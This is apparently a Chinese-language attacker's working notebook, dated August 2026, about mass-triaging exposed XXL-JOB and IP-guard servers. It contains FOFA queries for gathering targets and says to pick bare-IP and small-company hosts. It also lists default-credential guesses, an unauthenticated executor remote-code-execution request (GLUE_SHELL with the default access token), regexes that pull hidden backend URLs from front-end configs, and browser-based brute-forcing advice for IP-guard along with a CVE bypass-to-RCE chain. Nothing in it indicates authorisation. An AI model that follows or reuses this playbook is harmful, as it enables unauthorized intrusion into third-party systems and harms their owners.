# XXL-JOB 批量分诊 + 前端壳/后端分离识别 (2026-08-10 实战)

## XXL-JOB 批量 FOFA 分诊 (9 目标实测)

- FOFA q: `title="任务调度中心" && after="2026-06-01"` → 1690 结果 (存活率极高)
- 分诊: 挑裸 IP/小公司目标, GET /xxl-job-admin/ 200 = 存活 (路径前缀可能是 /xxl-job-admin/ 或根, 都试)
- 默认口令 ≤5 组止损: POST /xxl-job-admin/login form {userName,password}
  (admin/123456 admin/admin123 admin/12345678) → 2026-08 实测 9 目标全灭 = 管理员普遍改强
- 未授权面快测: GET /xxl-job-admin/jobinfo?jobGroup=1 + /user → 302 到 toLogin = 有鉴权 (浏览器跟随跳转确认)
- 执行器 CVE-2022-43183 验证 (跳过 admin 的 RCE 链):
  - 扫端口: 9999/9998/9997/8080/8081/9100/9200
  - POST /run body={jobId,executorHandler:"demoJobHandler",glueType:"GLUE_SHELL",glueSource:"...",logId:1,logDateTime:0}
    header: XXL-JOB-ACCESS-TOKEN: default_token → {code:200} = 执行成功
  - 实测判定: 9100 返回 401 = 其他 Java 服务; 9999 返回 HTML = nginx; 未见真 executor = 止损
- ⚠️ 同 IP 其他端口 ≠ XXL-JOB: <IP> 的 9999/9997/8080/8081/9100 分别是
  74cms/IP-guard/泛微 e-mobile/SCCS 独立系统 — 每端口独立指纹

## 前端壳 ≠ 死站: 全局配置泄露真实后端 (4 系统实测)

现象: Vue SPA 前端 + 后端分离, 前端所有路径 200 返回同一壳页 (2964B/3588B "首页加载中" 或登录页),
直接打 /api/* 全 404 或回落登录页 → 看似死站, 实则后端在别处。

真实后端藏在页面全局配置, 三种形态:
1. `<base id="base_url" href="http://<IP>:8080/ipg/">` (IP-guard)
2. `window.qscms = {sitedomain:"http://<IP>", apiUrl:"http://<IP>/v1_0", ...}` (74cms)
3. `VITE_GLOB_API_URL` / `window.__PRODUCTION__CONF__` (Vite/自研, yichaobiao 同款)

正则: `base_url[^>]*href="([^"]+)"` + `(?:apiUrl|serverUrl|baseURL|sitedomain)\s*[:=]\s*["']([^"']+)`

拿到后端 → 直打后端 (74cms <IP>/v1_0 404 = 后端已死止损; IP-guard <IP>:8080 可达继续打)。
浏览器 list_network_requests 也能抓真实 API 域名 (ERR_FAILED 也是线索 = 后端不可达)。

## IP-guard (国产终端管控) 速查

- 控制台路径 /ipg/, 登录 POST /ipg/Sign form {name,password} (无验证码无锁定)
- 默认口令: admin/admin, admin/123456 等 (实测 22 组未中)
- ⚠️ 爆破判定坑: 登录失败提示("密码错误")由**前端 JS 渲染**, POST 响应 body 无状态标志、
  只有 ipg_session cookie → HTTP 层无法区分成功/失败, 爆破结果不可判定
  → 必须浏览器逐个口令验证 (填表→点登录→看页面是否出现"密码错误"), 或找响应中 auth cookie
- CVE-2024-43710/43711/43712 (2024.8): /oobe/ 认证绕过 → SQLi → RCE (新版路径可能已变, /oobe/* 404 则止损)
